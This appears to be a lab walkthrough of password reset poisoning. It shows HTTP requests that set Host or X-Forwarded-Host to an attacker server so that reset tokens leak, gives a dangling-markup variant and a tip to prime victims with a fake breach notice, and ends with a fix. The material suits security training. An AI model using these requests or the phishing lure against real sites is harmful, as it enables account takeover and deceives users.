# Password reset poisoning

The flagship Host attack: make a vulnerable site email a reset link pointing to YOUR domain, steal the
token, take over the account.

## Precondition
The reset-link URL (or another sensitive email link) is built from the Host / `X-Forwarded-Host`
rather than a server-side configured domain.

## Attack
1. Trigger a reset for the VICTIM (their email/username), intercept the request, and point the domain
   at your server:
   ```
   POST /forgot-password HTTP/1.1
   Host: attacker-exploit-server.net
   ...
   username=victim
   ```
   If `Host` is validated, inject instead:
   ```
   Host: legit-site.com
   X-Forwarded-Host: attacker-exploit-server.net
   ```
2. The victim receives a GENUINE email from the site, with a valid token, but the link points to your
   domain: `https://attacker.../reset?token=0a1b2c...`.
3. When the victim clicks it (or an antivirus/link-preview scanner fetches it), the token arrives in
   your server's access log.
4. Submit the stolen token to the REAL site's reset endpoint, set a new password, log in. ATO.
   (Warm up the victim with a fake breach notice to raise click-through.)

## Variants / labs
- **Basic** (APPRENTICE): set `Host` to the exploit server; read the token from the exploit-server log.
- **Via middleware** (PRACTITIONER): Host is validated, so use `X-Forwarded-Host` (the middleware
  trusts it).
- **Via dangling markup** (EXPERT): you can't control the link domain, so inject HTML markup through
  the Host so the email leaks the token to your server without a click (email clients don't run JS;
  dangling markup does the exfil). Cross-ref the dangling-markup technique.

## Driving notes
Basic and dangling-markup need the exploit server AND the victim bot to click/fetch (OOB). You can
PROVE the poisoned link is generated (request your own reset with the attacker Host and observe the
link/token in the email or response), but the green solve needs the victim bot.

## Fix
Build reset links from a configured canonical domain; never from Host/X-Forwarded-Host. Make tokens
single-use and short-lived.
